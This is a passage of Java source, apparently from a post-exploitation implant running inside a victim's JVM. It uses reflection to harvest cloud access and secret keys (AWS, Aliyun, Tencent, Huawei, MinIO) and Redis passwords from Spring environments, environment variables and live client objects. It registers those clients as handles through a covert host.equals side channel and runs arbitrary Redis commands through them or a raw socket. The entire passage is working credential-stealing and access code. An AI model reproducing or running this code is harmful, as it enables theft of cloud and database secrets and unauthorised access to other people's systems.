            if (obj == null || visited.containsKey(obj)) continue;
            visited.put(obj, Boolean.TRUE);
            inspected++;

            String clsName = obj.getClass().getName();
            String lower = clsName.toLowerCase(Locale.ENGLISH);
            if (isCloudSdkClass(lower)) {
                extractCloudSdkObject(obj, pathLabel, items, dedupKeys, filter, maxItems, truncated);
            }
            if (depth < MAX_TRAVERSE_DEPTH && shouldTraverseCloudObject(lower)) {
                enqueueChildFields(obj, pathLabel, depth + 1, queue);
            }
        }
    }

    private static void scanCloudKeyValuePairs(Map kv, String sourceLabel, List items, Set dedupKeys,
            String filter, int maxItems, boolean[] truncated) {
        if (kv == null || kv.isEmpty()) return;
        Map collected = new LinkedHashMap();
        for (Iterator it = kv.entrySet().iterator(); it.hasNext() && !truncated[0];) {
            Map.Entry e = (Map.Entry) it.next();
            String k = String.valueOf(e.getKey());
            String kl = k.toLowerCase(Locale.ENGLISH);
            String v = safePlaintext(e.getValue());
            String provider = detectCloudProviderFromKey(kl);
            if (provider.length() == 0) continue;
            collected.put(k, v);
            Map item = new LinkedHashMap();
            item.put("category", "cloud_aksk");
            item.put("provider", provider);
            item.put("source", sourceLabel);
            item.put("key", k);
            item.put("value", v);
            addSecretItem(items, dedupKeys, filter, maxItems, truncated, item,
                    "cloud:kv:" + provider + ":" + k + ":" + v);
        }
    }

    private static String detectCloudProviderFromKey(String kl) {
        if (kl.indexOf("aws_access_key") >= 0 || kl.indexOf("aws_secret_access_key") >= 0 || kl.indexOf("aws_session_token") >= 0
                || kl.indexOf("aws.accesskey") >= 0 || kl.indexOf("aws.secretkey") >= 0 || kl.indexOf("cloud.aws.credentials") >= 0) {
            return "aws";
        }
        if (kl.indexOf("alibaba_cloud_") >= 0 || kl.indexOf("aliyun_") >= 0 || kl.indexOf("aliyun.") >= 0
                || kl.indexOf("alibaba.cloud.") >= 0 || kl.indexOf("oss_access_key") >= 0 || kl.indexOf("oss.access") >= 0) {
            return "aliyun";
        }
        if (kl.indexOf("tencentcloud_") >= 0 || kl.indexOf("qcloud_") >= 0 || kl.indexOf("tencent.") >= 0 || kl.indexOf("cos.secret") >= 0) {
            return "tencent";
        }
        if (kl.indexOf("huaweicloud_") >= 0 || kl.indexOf("huaweicloud.") >= 0 || kl.indexOf("obs.ak") >= 0 || kl.indexOf("obs.sk") >= 0) {
            return "huawei";
        }
        if (kl.indexOf("minio_") >= 0 || kl.indexOf("minio.") >= 0) {
            return "minio";
        }
        return "";
    }

    private static boolean isCloudSdkClass(String lower) {
        return lower.indexOf("aliyun") >= 0 || lower.indexOf("amazonaws") >= 0 || lower.indexOf("awssdk") >= 0
                || lower.indexOf("tencentcloud") >= 0 || lower.indexOf("qcloud.cos") >= 0
                || lower.indexOf("huaweicloud") >= 0 || lower.indexOf("com.obs.services") >= 0
                || lower.indexOf("io.minio") >= 0;
    }

    private static void extractCloudSdkObject(Object obj, String pathLabel, List items, Set dedupKeys,
            String filter, int maxItems, boolean[] truncated) {
        String clsName = obj.getClass().getName();
        String lower = clsName.toLowerCase(Locale.ENGLISH);
        String provider = "cloud";
        if (lower.indexOf("aliyun") >= 0) provider = "aliyun";
        else if (lower.indexOf("amazonaws") >= 0 || lower.indexOf("awssdk") >= 0) provider = "aws";
        else if (lower.indexOf("tencentcloud") >= 0 || lower.indexOf("qcloud") >= 0) provider = "tencent";
        else if (lower.indexOf("huaweicloud") >= 0 || lower.indexOf("com.obs") >= 0) provider = "huawei";
        else if (lower.indexOf("minio") >= 0) provider = "minio";

        Object creds = firstNonNull(
                invokeNoArgSafe(obj, "getCredentials"),
                invokeNoArgSafe(obj, "resolveCredentials"),
                invokeNoArgSafe(obj, "fetch"));
        if (creds == null) {
            Object cp = firstNonNull(getFieldVal(obj, "credsProvider"), getFieldVal(obj, "credentialsProvider"), getFieldVal(obj, "provider"));
            if (cp != null) {
                creds = firstNonNull(invokeNoArgSafe(cp, "getCredentials"),
                        invokeNoArgSafe(cp, "resolveCredentials"),
                        invokeNoArgSafe(cp, "fetch"));
            }
        }
        Object target = creds != null ? creds : obj;

        String ak = firstStringArr(new Object[]{
                invokeNoArgSafe(target, "getAccessKeyId"),
                invokeNoArgSafe(target, "getAWSAccessKeyId"),
                invokeNoArgSafe(target, "accessKeyId"),
                invokeNoArgSafe(target, "getSecretId"),
                invokeNoArgSafe(target, "getCOSAccessKeyId"),
                invokeNoArgSafe(target, "getAk"),
                invokeNoArgSafe(target, "getAccessKey"),
                invokeNoArgSafe(target, "accessKey"),
                getFieldVal(target, "accessKeyId"),
                getFieldVal(target, "accessKey"),
                getFieldVal(target, "secretId"),
                getFieldVal(target, "ak")});
        String sk = firstStringArr(new Object[]{
                invokeNoArgSafe(target, "getSecretAccessKey"),
                invokeNoArgSafe(target, "getAWSSecretKey"),
                invokeNoArgSafe(target, "secretAccessKey"),
                invokeNoArgSafe(target, "getSecretKey"),
                invokeNoArgSafe(target, "getCOSSecretKey"),
                invokeNoArgSafe(target, "getSk"),
                invokeNoArgSafe(target, "secretKey"),
                getFieldVal(target, "secretAccessKey"),
                getFieldVal(target, "secretKey"),
                getFieldVal(target, "sk")});
        String sts = firstStringArr(new Object[]{
                invokeNoArgSafe(target, "getSecurityToken"),
                invokeNoArgSafe(target, "getSessionToken"),
                invokeNoArgSafe(target, "sessionToken"),
                invokeNoArgSafe(target, "getToken"),
                getFieldVal(target, "securityToken"),
                getFieldVal(target, "sessionToken"),
                getFieldVal(target, "token")});
        String endpoint = firstString(
                invokeNoArgSafe(obj, "getEndpoint"),
                getFieldVal(obj, "endpoint"),
                getFieldVal(obj, "baseUrl"));

        if (ak.length() > 0 || sk.length() > 0 || sts.length() > 0) {
            Map item = new LinkedHashMap();
            item.put("category", "cloud_aksk");
            item.put("provider", provider);
            item.put("source", clsName);
            item.put("object_path", pathLabel);
            putIfNonEmpty(item, "access_key", ak);
            putIfNonEmpty(item, "secret_key", sk);
            putIfNonEmpty(item, "session_token", sts);
            putIfNonEmpty(item, "endpoint", endpoint);
            addSecretItem(items, dedupKeys, filter, maxItems, truncated, item,
                    "cloud:sdk:" + provider + ":" + ak + ":" + sk);
        }
    }

    // ==================== Category 6: redis + redis_handle_id ====================

    private void scanRedisClientsAndConfig(Object host, IdentityHashMap loaders, List environments, List beans,
            List items, List redisHandles, Set dedupKeys, String filter, int maxItems, boolean[] truncated) {
        // 6a. Redis properties from Spring Environment & process env
        for (int i = 0; i < environments.size() && !truncated[0]; i++) {
            Object[] entry = (Object[]) environments.get(i);
            Object env = entry[1];
            try {
                Object sourcesObj = invokeNoArg(env, "getPropertySources");
                if (!(sourcesObj instanceof Iterable)) continue;
                for (Iterator it = ((Iterable) sourcesObj).iterator(); it.hasNext() && !truncated[0];) {
                    Map psMap = readPropertySourceMap(it.next());
                    Map redisCfg = new LinkedHashMap();
                    for (Iterator pit = psMap.entrySet().iterator(); pit.hasNext();) {
                        Map.Entry pe = (Map.Entry) pit.next();
                        String k = String.valueOf(pe.getKey());
                        String kl = k.toLowerCase(Locale.ENGLISH);
                        if (kl.startsWith("spring.redis.") || kl.startsWith("spring.data.redis.") || kl.startsWith("redis.")) {
                            redisCfg.put(k, safePlaintext(pe.getValue()));
                        }
                    }
                    if (!redisCfg.isEmpty()) {
                        Map item = new LinkedHashMap();
                        item.put("category", "redis");
                        item.put("source", "spring_env");
                        item.put("context", String.valueOf(entry[0]));
                        putIfNonEmpty(item, "host", firstString(redisCfg.get("spring.data.redis.host"), redisCfg.get("spring.redis.host"), redisCfg.get("redis.host")));
                        putIfNonEmpty(item, "port", firstString(redisCfg.get("spring.data.redis.port"), redisCfg.get("spring.redis.port"), redisCfg.get("redis.port")));
                        putIfNonEmpty(item, "database", firstString(redisCfg.get("spring.data.redis.database"), redisCfg.get("spring.redis.database"), redisCfg.get("redis.database")));
                        putIfNonEmpty(item, "username", firstString(redisCfg.get("spring.data.redis.username"), redisCfg.get("spring.redis.username"), redisCfg.get("redis.username")));
                        putIfNonEmpty(item, "password", firstString(redisCfg.get("spring.data.redis.password"), redisCfg.get("spring.redis.password"), redisCfg.get("redis.password")));
                        putIfNonEmpty(item, "url", firstString(redisCfg.get("spring.data.redis.url"), redisCfg.get("spring.redis.url"), redisCfg.get("redis.url")));
                        item.put("properties", redisCfg);
                        addSecretItem(items, dedupKeys, filter, maxItems, truncated, item,
                                "redis:env:" + entry[0] + ":" + item.get("host") + ":" + item.get("port") + ":" + item.get("password"));
                    }
                }
            } catch (Throwable ignored) {}
        }

        // 6a-extra. Process env & System properties for REDIS_*
        Map procRedisCfg = new LinkedHashMap();
        for (Iterator it = System.getenv().entrySet().iterator(); it.hasNext();) {
            Map.Entry e = (Map.Entry) it.next();
            String k = String.valueOf(e.getKey());
            String kl = k.toLowerCase(Locale.ENGLISH);
            if (kl.startsWith("redis_") || kl.startsWith("spring_redis_") || kl.startsWith("spring_data_redis_")) {
                procRedisCfg.put(k, safePlaintext(e.getValue()));
            }
        }
        if (!procRedisCfg.isEmpty()) {
            Map item = new LinkedHashMap();
            item.put("category", "redis");
            item.put("source", "process_env");
            putIfNonEmpty(item, "host", firstString(procRedisCfg.get("REDIS_HOST"), procRedisCfg.get("SPRING_DATA_REDIS_HOST"), procRedisCfg.get("SPRING_REDIS_HOST")));
            putIfNonEmpty(item, "port", firstString(procRedisCfg.get("REDIS_PORT"), procRedisCfg.get("SPRING_DATA_REDIS_PORT"), procRedisCfg.get("SPRING_REDIS_PORT")));
            putIfNonEmpty(item, "password", firstString(procRedisCfg.get("REDIS_PASSWORD"), procRedisCfg.get("SPRING_DATA_REDIS_PASSWORD"), procRedisCfg.get("SPRING_REDIS_PASSWORD")));
            putIfNonEmpty(item, "url", firstString(procRedisCfg.get("REDIS_URL"), procRedisCfg.get("REDIS_URI"), procRedisCfg.get("SPRING_REDIS_URL")));
            item.put("properties", procRedisCfg);
            addSecretItem(items, dedupKeys, filter, maxItems, truncated, item, "redis:proc_env:" + procRedisCfg.toString());
        }

        // 6b. Live RedisTemplate / ConnectionFactory / JedisPool / Jedis / RedissonClient instances
        IdentityHashMap seenClients = new IdentityHashMap();
        for (int i = 0; i < beans.size() && !truncated[0]; i++) {
            Object[] b = (Object[]) beans.get(i);
            String pathLabel = b[0] + ":" + b[1];
            Object bean = b[2];
            inspectPotentialRedisObject(host, bean, String.valueOf(b[1]), pathLabel, seenClients, items, redisHandles, dedupKeys, filter, maxItems, truncated);
            if (bean != null) {
                Class cls = bean.getClass();
                for (int c = 0; cls != null && cls != Object.class && c < 4 && !truncated[0]; c++) {
                    Field[] fs = cls.getDeclaredFields();
                    for (int fi = 0; fi < fs.length && !truncated[0]; fi++) {
                        if (Modifier.isStatic(fs[fi].getModifiers()) || fs[fi].getType().isPrimitive()) continue;
                        try {
                            fs[fi].setAccessible(true);
                            Object fv = fs[fi].get(bean);
                            if (fv != null) {
                                inspectPotentialRedisObject(host, fv, String.valueOf(b[1]) + "." + fs[fi].getName(),
                                        pathLabel + "." + fs[fi].getName(), seenClients, items, redisHandles, dedupKeys, filter, maxItems, truncated);
                            }
                        } catch (Throwable ignored) {}
                    }
                    cls = cls.getSuperclass();
                }
            }
        }
    }

    private void inspectPotentialRedisObject(Object host, Object obj, String beanName, String pathLabel,
            IdentityHashMap seenClients, List items, List redisHandles, Set dedupKeys, String filter, int maxItems, boolean[] truncated) {
        if (obj == null) return;
        Object candidate = obj;
        String clsName = candidate.getClass().getName();

        // Unwrap RedisTemplate -> RedisConnectionFactory
        if (clsName.indexOf("RedisTemplate") >= 0
                || implementsInterfaceNamed(candidate.getClass(), "org.springframework.data.redis.core.RedisOperations")) {
            Object factory = invokeNoArgSafe(candidate, "getConnectionFactory");
            if (factory != null) {
                candidate = factory;
                clsName = candidate.getClass().getName();
            }
        }

        String clientType = classifyRedisClient(candidate);
        if (clientType.length() == 0) return;
        if (seenClients.containsKey(candidate)) return;
        seenClients.put(candidate, Boolean.TRUE);

        Map connInfo = extractRedisClientInfo(candidate, clientType);
        String handleId = registerHostObjectHandle(host, candidate);

        Map item = new LinkedHashMap();
        item.put("category", "redis");
        item.put("source", "live_client");
        item.put("client_type", clientType);
        item.put("class_name", clsName);
        item.put("bean_name", beanName);
        item.put("object_path", pathLabel);
        if (handleId.length() > 0) {
            item.put("redis_handle_id", handleId);
        }
        item.putAll(connInfo);

        if (handleId.length() > 0) {
            Map handleEntry = new LinkedHashMap();
            handleEntry.put("redis_handle_id", handleId);
            handleEntry.put("client_type", clientType);
            handleEntry.put("class_name", clsName);
            handleEntry.put("bean_name", beanName);
            handleEntry.putAll(connInfo);
            redisHandles.add(handleEntry);
        }

        addSecretItem(items, dedupKeys, filter, maxItems, truncated, item,
                "redis:client:" + clientType + ":" + System.identityHashCode(candidate));
    }

    private static String classifyRedisClient(Object obj) {
        Class cls = obj.getClass();
        String name = cls.getName();
        if (implementsInterfaceNamed(cls, "org.springframework.data.redis.connection.RedisConnectionFactory")
                || name.indexOf("LettuceConnectionFactory") >= 0
                || name.indexOf("JedisConnectionFactory") >= 0) {
            return "spring_redis_connection_factory";
        }
        if (name.indexOf("JedisPool") >= 0 && name.indexOf("Factory") < 0 && name.indexOf("Config") < 0) return "jedis_pool";
        if (name.indexOf("Jedis") >= 0 && name.indexOf("Factory") < 0 && name.indexOf("Config") < 0) return "jedis";
        if (implementsInterfaceNamed(cls, "org.redisson.api.RedissonClient") || name.indexOf("Redisson") >= 0) {
            if (name.indexOf("Config") < 0) return "redisson";
        }
        return "";
    }

    private static Map extractRedisClientInfo(Object client, String clientType) {
        Map info = new LinkedHashMap();
        if ("spring_redis_connection_factory".equals(clientType)) {
            Object cfg = invokeNoArgSafe(client, "getStandaloneConfiguration");
            Object src = cfg != null ? cfg : client;
            putIfNonEmpty(info, "host", firstString(invokeNoArgSafe(src, "getHostName"), invokeNoArgSafe(client, "getHostName"), getFieldVal(src, "hostName")));
            putIfNonEmpty(info, "port", firstString(invokeNoArgSafe(src, "getPort"), invokeNoArgSafe(client, "getPort"), getFieldVal(src, "port")));
            putIfNonEmpty(info, "database", firstString(invokeNoArgSafe(src, "getDatabase"), invokeNoArgSafe(client, "getDatabase"), getFieldVal(src, "database")));
            putIfNonEmpty(info, "username", firstString(invokeNoArgSafe(src, "getUsername"), getFieldVal(src, "username")));
            String pw = extractSpringRedisPassword(src);
            if (pw.length() == 0 && src != client) pw = extractSpringRedisPassword(client);
            putIfNonEmpty(info, "password", pw);
            Object ssl = firstNonNull(invokeNoArgSafe(client, "isUseSsl"), getFieldVal(client, "useSsl"));
            if (ssl != null) info.put("ssl", String.valueOf(ssl));
            return info;
        }
        if ("jedis_pool".equals(clientType) || "jedis".equals(clientType)) {
            Object jc = "jedis".equals(clientType) ? invokeNoArgSafe(client, "getClient") : null;
            Object internalPool = getFieldVal(client, "internalPool");
            Object factory = internalPool != null ? getFieldVal(internalPool, "factory") : getFieldVal(client, "factory");
            Object cfg = factory != null ? firstNonNull(getFieldVal(factory, "clientConfig"), getFieldVal(factory, "jedisSocketFactory")) : null;
            putIfNonEmpty(info, "host", firstString(
                    invokeNoArgSafe(jc, "getHost"),
                    invokeNoArgSafe(cfg, "getHost"),
                    getFieldVal(jc, "host"),
                    getFieldVal(factory, "host"),
                    extractHostPortHost(firstNonNull(getFieldVal(factory, "hostAndPort"), getFieldVal(jc, "hostAndPort")))));
            putIfNonEmpty(info, "port", firstString(
                    invokeNoArgSafe(jc, "getPort"),
                    invokeNoArgSafe(cfg, "getPort"),
                    getFieldVal(jc, "port"),
                    getFieldVal(factory, "port"),
                    extractHostPortPort(firstNonNull(getFieldVal(factory, "hostAndPort"), getFieldVal(jc, "hostAndPort")))));
            putIfNonEmpty(info, "database", firstString(invokeNoArgSafe(jc, "getDB"), invokeNoArgSafe(cfg, "getDatabase"), getFieldVal(factory, "database")));
            putIfNonEmpty(info, "username", firstString(invokeNoArgSafe(jc, "getUser"), invokeNoArgSafe(cfg, "getUser"), getFieldVal(factory, "user")));
            putIfNonEmpty(info, "password", firstString(invokeNoArgSafe(jc, "getPassword"), invokeNoArgSafe(cfg, "getPassword"), getFieldVal(factory, "password")));
            Object ssl = firstNonNull(invokeNoArgSafe(jc, "isSsl"), invokeNoArgSafe(cfg, "isSsl"), getFieldVal(factory, "ssl"));
            if (ssl != null) info.put("ssl", String.valueOf(ssl));
            return info;
        }
        if ("redisson".equals(clientType)) {
            Object cfg = firstNonNull(invokeNoArgSafe(client, "getConfig"), getFieldVal(client, "config"));
            if (cfg != null) {
                Object single = firstNonNull(getFieldVal(cfg, "singleServerConfig"), invokeNoArgSafe(cfg, "useSingleServer"));
                Object target = single != null ? single : firstNonNull(getFieldVal(cfg, "clusterServersConfig"), getFieldVal(cfg, "sentinelServersConfig"));
                if (target != null) {
                    String addr = firstString(invokeNoArgSafe(target, "getAddress"), getFieldVal(target, "address"));
                    if (addr.length() > 0) {
                        parseRedisUriIntoMap(addr, info);
                    }
                    putIfNonEmpty(info, "username", firstString(invokeNoArgSafe(target, "getUsername"), getFieldVal(target, "username")));
                    putIfNonEmpty(info, "password", firstString(invokeNoArgSafe(target, "getPassword"), getFieldVal(target, "password")));
                    putIfNonEmpty(info, "database", firstString(invokeNoArgSafe(target, "getDatabase"), getFieldVal(target, "database")));
                }
            }
        }
        return info;
    }

    private static String extractSpringRedisPassword(Object src) {
        if (src == null) return "";
        Object pw = invokeNoArgSafe(src, "getPassword");
        if (pw == null) pw = getFieldVal(src, "password");
        if (pw == null) return "";
        if (pw instanceof String) return (String) pw;
        if (pw instanceof char[]) return new String((char[]) pw);
        // RedisPassword.get() -> char[] or Optional<char[]>
        Object inner = invokeNoArgSafe(pw, "get");
        if (inner instanceof char[]) return new String((char[]) inner);
        if (inner instanceof String) return (String) inner;
        Object toChar = invokeNoArgSafe(pw, "toOptional");
        if (toChar != null) {
            Object present = invokeNoArgSafe(toChar, "isPresent");
            if (Boolean.TRUE.equals(present)) {
                Object v = invokeNoArgSafe(toChar, "get");
                if (v instanceof char[]) return new String((char[]) v);
            }
        }
        return "";
    }

    private String registerHostObjectHandle(Object host, Object target) {
        if (host == null || target == null) return "";
        try {
            ClassLoader cl = target.getClass().getClassLoader();
            String loaderId = cl != null ? (cl.getClass().getName() + "@" + Integer.toHexString(System.identityHashCode(cl))) : "bootstrap@0:0";
            Object[] metaOut = new Object[2];
            if (host.equals(new Object[]{"register_object_handle", target, loaderId, target.getClass().getName(), metaOut}) && metaOut[0] != null) {
                return String.valueOf(metaOut[0]);
            }
        } catch (Throwable ignored) {}
        return "";
    }

    // ==================== Redis Execution (Handle Reuse + RESP2 Socket) ====================

    private void handleRedisExec(Object host, Map args, Map out, boolean readOnly) {
        String command = argString(args, "command", "").trim();
        if (command.length() == 0) {
            setErr(out, "invalid_argument", "command is required");
            return;
        }
        List cmdArgs = parseRedisCommandArgs(args.get("args"));
        // Support inline multi-word command like "CLIENT LIST" or "PING\tbar" if args empty
        if (cmdArgs.isEmpty() && containsWhitespace(command)) {
            List parts = splitShellTokens(command);
            if (!parts.isEmpty()) {
                command = (String) parts.get(0);
                for (int i = 1; i < parts.size(); i++) {
                    cmdArgs.add(parts.get(i));
                }
            }
        }
        String upperCmd = command.toUpperCase(Locale.ENGLISH);
        if (readOnly && !isReadOnlyRedisCommand(upperCmd, cmdArgs)) {
            setErr(out, "read_only_violation", "Redis command denied in read-only mode: " + upperCmd);
            return;
        }

        int timeoutMS = parseInt(argString(args, "timeout_ms", String.valueOf(DEFAULT_REDIS_TIMEOUT_MS)), DEFAULT_REDIS_TIMEOUT_MS);
        if (timeoutMS <= 0) timeoutMS = DEFAULT_REDIS_TIMEOUT_MS;
        if (timeoutMS > MAX_REDIS_TIMEOUT_MS) timeoutMS = MAX_REDIS_TIMEOUT_MS;

        String handleId = argString(args, "redis_handle_id", "").trim();
        if (handleId.length() > 0) {
            Object[] resolvedOut = new Object[3];
            Object[] errOut = new Object[1];
            boolean resolved = false;
            try {
                resolved = host.equals(new Object[]{"resolve_object_handle", handleId, resolvedOut, errOut});
            } catch (Throwable ignored) {}
            if (!resolved || resolvedOut[0] == null) {
                String rawErr = errOut[0] != null ? String.valueOf(errOut[0]) : "";
                String code = rawErr.startsWith("handle_expired:") ? "handle_expired" : "handle_not_found";
                setErr(out, code, rawErr.length() > 0 ? rawErr : ("redis_handle_id not found: " + handleId));
                return;
            }
            executeRedisViaHandle(handleId, resolvedOut[0], upperCmd, cmdArgs, timeoutMS, out);
            return;
        }

        String hostAddr = argString(args, "host", "127.0.0.1").trim();
        if (hostAddr.length() == 0) hostAddr = "127.0.0.1";
        int port = parseInt(argString(args, "port", "6379"), 6379);
        if (port <= 0 || port > 65535) {
            setErr(out, "invalid_argument", "invalid redis port: " + port);
            return;
        }
        String username = argString(args, "username", "");
        String password = argString(args, "password", "");
        int database = parseInt(argString(args, "database", "0"), 0);
        if (database < 0) database = 0;
        boolean useSsl = "1".equals(argString(args, "ssl", "0")) || "true".equalsIgnoreCase(argString(args, "ssl", "false"));

        executeRedisViaResp2Socket(hostAddr, port, username, password, database, useSsl, timeoutMS, upperCmd, cmdArgs, "socket_resp2", "", out);
    }

    private static boolean isReadOnlyRedisCommand(String upperCmd, List args) {
        if ("PING".equals(upperCmd) || "INFO".equals(upperCmd) || "DBSIZE".equals(upperCmd)
                || "TYPE".equals(upperCmd) || "TTL".equals(upperCmd) || "PTTL".equals(upperCmd)
                || "STRLEN".equals(upperCmd) || "EXISTS".equals(upperCmd) || "KEYS".equals(upperCmd)
                || "SCAN".equals(upperCmd) || "GET".equals(upperCmd) || "MGET".equals(upperCmd)
                || "HGET".equals(upperCmd) || "HGETALL".equals(upperCmd) || "HKEYS".equals(upperCmd)
                || "LRANGE".equals(upperCmd) || "LLEN".equals(upperCmd) || "SMEMBERS".equals(upperCmd)
                || "SCARD".equals(upperCmd) || "ZRANGE".equals(upperCmd) || "ZCARD".equals(upperCmd)
                || "OBJECT".equals(upperCmd)) {
            return true;
        }
        if ("CLIENT".equals(upperCmd) && !args.isEmpty()) {
            String sub = stringVal(args.get(0)).trim().toUpperCase(Locale.ENGLISH);
            return "LIST".equals(sub);
        }
        if ("CONFIG".equals(upperCmd) && !args.isEmpty()) {
            String sub = stringVal(args.get(0)).trim().toUpperCase(Locale.ENGLISH);
            return "GET".equals(sub);
        }
        return false;
    }

    private void executeRedisViaHandle(String handleId, Object target, String upperCmd, List cmdArgs, int timeoutMS, Map out) {
        String cType = classifyRedisClient(target);
        if (target.getClass().getName().indexOf("RedisTemplate") >= 0
                || implementsInterfaceNamed(target.getClass(), "org.springframework.data.redis.core.RedisOperations")) {
            Object factory = invokeNoArgSafe(target, "getConnectionFactory");
            if (factory != null) {
                target = factory;
                cType = "spring_redis_connection_factory";
            }
        }

        if ("spring_redis_connection_factory".equals(cType)) {
            Object conn = null;
            try {
                conn = invokeNoArg(target, "getConnection");
                if (conn != null) {
                    byte[][] rawArgs = toByteMatrix(cmdArgs);
                    Method execM = findMethod(conn.getClass(), "execute", new Class[]{String.class, byte[][].class});
                    if (execM != null) {
                        Object reply = execM.invoke(conn, new Object[]{upperCmd, rawArgs});
                        writeHandleReplySuccess(out, "handle_factory", handleId, upperCmd, reply,
                                extractRedisClientInfo(target, cType));
                        return;
                    }
                }
            } catch (Throwable ignored) {
            } finally {
                if (conn != null) {
                    try { invokeNoArg(conn, "close"); } catch (Throwable ignored) {}
                }
            }
        } else if ("jedis_pool".equals(cType) || "jedis".equals(cType)) {
            Object jedis = null;
            boolean closeAfter = "jedis_pool".equals(cType);
            try {
                jedis = closeAfter ? invokeNoArg(target, "getResource") : target;
                if (jedis != null) {
                    Object reply = invokeJedisCommand(jedis, upperCmd, cmdArgs);
                    if (reply != UNSUPPORTED_SENTINEL) {
                        writeHandleReplySuccess(out, closeAfter ? "handle_jedis_pool" : "handle_jedis", handleId,
                                upperCmd, reply, extractRedisClientInfo(target, cType));
                        return;
                    }
                }
            } catch (Throwable ignored) {
            } finally {
                if (closeAfter && jedis != null) {
                    try { invokeNoArg(jedis, "close"); } catch (Throwable ignored) {}
                }
            }
        }

        // Fallback: reuse runtime-extracted host/port/username/password/database/ssl over native RESP2 Socket
        Map info = extractRedisClientInfo(target, cType);
        String hostAddr = stringVal(info.get("host"));
        if (hostAddr.length() == 0) hostAddr = "127.0.0.1";
        int port = parseInt(stringVal(info.get("port")), 6379);
        String username = stringVal(info.get("username"));
        String password = stringVal(info.get("password"));
        int database = parseInt(stringVal(info.get("database")), 0);
        boolean useSsl = "true".equalsIgnoreCase(stringVal(info.get("ssl")));
        String mode = "redisson".equals(cType) ? "handle_redisson_socket" : "handle_extracted_socket";
        executeRedisViaResp2Socket(hostAddr, port, username, password, database, useSsl, timeoutMS, upperCmd, cmdArgs, mode, handleId, out);
    }

    private static final Object UNSUPPORTED_SENTINEL = new Object();

    private static Object invokeJedisCommand(Object jedis, String upperCmd, List cmdArgs) {
        try {
            byte[][] rawArgs = toByteMatrix(cmdArgs);
            Method sendCmdStr = findMethod(jedis.getClass(), "sendCommand", new Class[]{String.class, byte[][].class});
            if (sendCmdStr != null) {
                return sendCmdStr.invoke(jedis, new Object[]{upperCmd, rawArgs});
            }
            Class cmdCls = findLoadedClass(jedis.getClass().getClassLoader(), "redis.clients.jedis.Protocol$Command");
            if (cmdCls != null) {
                Object enumVal = Enum.valueOf(cmdCls, upperCmd);
                Method sendCmdEnum = findMethod(jedis.getClass(), "sendCommand", new Class[]{cmdCls, byte[][].class});
                if (sendCmdEnum != null) {
                    return sendCmdEnum.invoke(jedis, new Object[]{enumVal, rawArgs});
                }
            }
        } catch (Throwable ignored) {}
        return UNSUPPORTED_SENTINEL;
    }

    private static void writeHandleReplySuccess(Map out, String mode, String handleId, String cmd, Object rawReply, Map info) {
        Object norm = normalizeJavaReplyToNtlv(rawReply);
        out.put("ok", "1");
        out.put("execution_mode", mode);
        out.put("redis_handle_id", handleId);
        out.put("command", cmd);
        out.put("reply_type", inferReplyType(norm));
        if (norm != null) out.put("reply", norm);
        out.put("reply_text", formatReplyText(norm));
        if (info != null) {
            putIfNonEmpty(out, "host", stringVal(info.get("host")));
            putIfNonEmpty(out, "port", stringVal(info.get("port")));
            putIfNonEmpty(out, "database", stringVal(info.get("database")));
        }
    }

    private void executeRedisViaResp2Socket(String host, int port, String username, String password, int database,
            boolean useSsl, int timeoutMS, String upperCmd, List cmdArgs, String mode, String handleId, Map out) {
        out.put("execution_mode", mode);
        if (handleId != null && handleId.length() > 0) {
            out.put("redis_handle_id", handleId);
        }
        out.put("host", host);
        out.put("port", String.valueOf(port));
        out.put("database", String.valueOf(database));
        out.put("command", upperCmd);
        Socket sock = null;
        try {
            if (useSsl) {
                sock = SSLSocketFactory.getDefault().createSocket();
            } else {
                sock = new Socket();
            }
            sock.connect(new InetSocketAddress(host, port), timeoutMS);
            sock.setSoTimeout(timeoutMS);

            OutputStream os = sock.getOutputStream();
            BufferedInputStream bis = new BufferedInputStream(sock.getInputStream());

            if (password != null && password.length() > 0) {
                List authArgs = new ArrayList();
                if (username != null && username.length() > 0) {
                    authArgs.add(username);
                }
                authArgs.add(password);
                writeResp2Command(os, "AUTH", authArgs);
                Object[] authResp = readResp2Value(bis, 0);
                if ("error".equals(authResp[0]) && username != null && username.length() > 0) {
                    List fallbackAuth = new ArrayList();
                    fallbackAuth.add(password);
                    writeResp2Command(os, "AUTH", fallbackAuth);
                    authResp = readResp2Value(bis, 0);
                }
                if ("error".equals(authResp[0])) {
                    setErr(out, "redis_auth_failed", String.valueOf(authResp[1]));
                    return;
                }
            }

            if (database > 0) {
                List selArgs = new ArrayList();
                selArgs.add(String.valueOf(database));
                writeResp2Command(os, "SELECT", selArgs);
                Object[] selResp = readResp2Value(bis, 0);
                if ("error".equals(selResp[0])) {
                    setErr(out, "redis_select_failed", String.valueOf(selResp[1]));
                    return;
                }
            }

            writeResp2Command(os, upperCmd, cmdArgs);
            Object[] reply = readResp2Value(bis, 0);
            String rType = (String) reply[0];
            Object rVal = reply[1];

            if ("error".equals(rType)) {
                setErr(out, "redis_command_error", String.valueOf(rVal));
                out.put("reply_type", "error");
                out.put("reply_text", String.valueOf(rVal));
                return;
            }

            Object norm = normalizeJavaReplyToNtlv(rVal);
            out.put("ok", "1");
            out.put("execution_mode", mode);
            if (handleId != null && handleId.length() > 0) {
                out.put("redis_handle_id", handleId);
            }
            out.put("host", host);
            out.put("port", String.valueOf(port));
            out.put("database", String.valueOf(database));
            out.put("command", upperCmd);
            out.put("reply_type", rType);
            if (norm != null) {
                out.put("reply", norm);
            }
            out.put("reply_text", formatReplyText(norm));
        } catch (Throwable t) {
            setErr(out, "redis_io_error", t.getClass().getName() + ": " + String.valueOf(t.getMessage()));
        } finally {
            if (sock != null) {
                try { sock.close(); } catch (Throwable ignored) {}
            }
        }
    }

    private static void writeResp2Command(OutputStream os, String cmd, List args) throws IOException {
        int total = 1 + (args != null ? args.size() : 0);
        ByteArrayOutputStream buf = new ByteArrayOutputStream(128);
        buf.write(utf8Bytes("*" + total + "\r\n"));
        writeResp2Bulk(buf, utf8Bytes(cmd));
        if (args != null) {
            for (int i = 0; i < args.size(); i++) {
                Object a = args.get(i);
                byte[] ab = (a instanceof byte[]) ? (byte[]) a : utf8Bytes(stringVal(a));
                writeResp2Bulk(buf, ab);
            }
        }
        os.write(buf.toByteArray());
        os.flush();
    }

    private static void writeResp2Bulk(ByteArrayOutputStream buf, byte[] data) throws IOException {
        buf.write(utf8Bytes("$" + data.length + "\r\n"));
        buf.write(data);
        buf.write('\r');
        buf.write('\n');
    }

    private static Object[] readResp2Value(InputStream is, int depth) throws IOException {
        if (depth > MAX_RESP_DEPTH) {
            throw new IOException("RESP2 nesting depth exceeded");
        }
        int prefix = is.read();
        if (prefix < 0) {
